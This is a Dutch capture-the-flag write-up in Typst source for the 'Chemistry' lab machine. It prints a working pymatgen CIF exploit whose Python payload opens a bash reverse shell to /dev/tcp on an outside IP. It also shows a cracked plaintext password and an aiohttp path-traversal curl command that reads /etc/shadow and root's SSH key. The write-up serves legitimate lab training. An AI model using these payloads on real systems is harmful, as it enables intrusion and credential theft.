#import "/template.typ": article

#document(
  "/writeups/chemistry.html",
  title: "Chemistry",
  date: datetime(year: 2024, month: 11, day: 3),
  keywords: ("linux", "easy"),
)[
  #show: article

  Een poortscan toont aan dat er een website draait op poort 5000.

  ```
  Starting Nmap 7.92 ( https://nmap.org ) at 2024-11-03 15:16 CET
  Nmap scan report for 10.10.11.38
  Host is up (0.025s latency).
  Not shown: 998 closed tcp ports (reset)
  PORT     STATE SERVICE
  22/tcp   open  ssh
  5000/tcp open  upnp

  Nmap done: 1 IP address (1 host up) scanned in 0.31 seconds
  ```

  Op deze site draait een programma om CIF bestanden uit te lezen. Een snelle
  google actie leert dat er een bekende exploit is voor python gebaseerde code
  die iets met CIF doet, #link(
    "https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f",
  )[CVE Linkje]. .

  = Foothold

  De POC gebruiken om een foothold te krijgen is relatief eenvoudig. Eerst
  checken met een `curl` payload of er daadwerkelijk een exploit is. Hier
  krijgen ik een response op terug dus er kan een revshell opgezet worden met de
  volgende CIF data.

  #quote[
    Eerst block is de `<PAYLOAD>` waarde maar dan geformatteerd ipv als
    oneliner.
  ]

  ```python
  [d for d in ()
    .__class__.__mro__[1]
    .__getattribute__(*[().__class__.__mro__[1]]+["__sub" + "classes__"]) ()
    if d.__name__ == "BuiltinImporter"
  ][0].load_module ("os").system ("/bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.16.30/9001 0>&1'")
  ```

  ```cif
  data_5yOhtAoR
  _audit_creation_date            2018-06-08
  _audit_creation_method          "Pymatgen CIF Parser Arbitrary Code Execution Exploit"

  loop_
  _parent_propagation_vector.id
  _parent_propagation_vector.kxkykz
  k1 [0 0 0]

  _space_group_magn.transform_BNS_Pp_abc  'a,b,<PAYLOAD>;0,0,0'


  _space_group_magn.number_BNS  62.448
  _space_group_magn.name_BNS  "P  n'  m  a'  "
  ```

  == Deel twee

  Met een shell kan er gezocht worden naar meer data. In `/etc/passwd` vind ik
  drie users:

  ```bash
  app@chemistry:~$ cat /etc/passwd | grep bash
  root:x:0:0:root:/root:/bin/bash
  rosa:x:1000:1000:rosa:/home/rosa:/bin/bash
  app:x:1001:1001:,,,:/home/app:/bin/bash
  ```

  Hiervan is de `app` user degene waarmee ik binnen ben gekomen.

  In de home folder vind ik een `database.db`. Dit lokaal gekopieerd voor
  analyse en hier is een een users tabel met md5 hashes. Kleine hashcat later en
  ik heb de login voor rosa en daarmee ook gelijk SSH mogelijkheid te pakken.

  ```
  rosa:unicorniosrosados
  ```

  = Privesc

  Initieel kom ik niet veel tegen, de `rosa` user mag niet heel veel. Wel draait
  er nog een service op poort `8080` die niet met nmap tevoorschijn kwam.

  Hier draait een site monitoring tool waar je alle services die draaien kan
  tonen, er zijn ook knoppen voor `start` en `stop` maar hier hangt zo te zien
  niks achter. De output van `list_services` komt overeen met de output van
  `service --status-all`. Het lijkt er dus op dat hier puur een systeem commando
  gedraaid wordt.

  Naar wat zoeken vind ik een #link(
    "https://security.snyk.io/vuln/SNYK-PYTHON-AIOHTTP-6209406",
  )[CVE] in `aiohttp`, de server die dit draait. Hiermee heb ik toegang tot de
  bestanden op de server en dit draait ook als root. Een voorbeeldje van het
  script/command:

  ```bash
  curl --path-as-is 'http://localhost:8080/../../../etc/shadow'
  ```

  Dit is makkelijk aan te passen om de `root.txt` uit te lezen maar ik wil meer.

  == Shell als root

  Met bovenstaande kan ik natuurlijk gelijk `/root/root.txt` downloaden maar een
  andere is `/root/.ssh/id_rsa`. Hiermee krijg ik de private SSH key van de root
  user die te gebruiken is voor SSH.
]
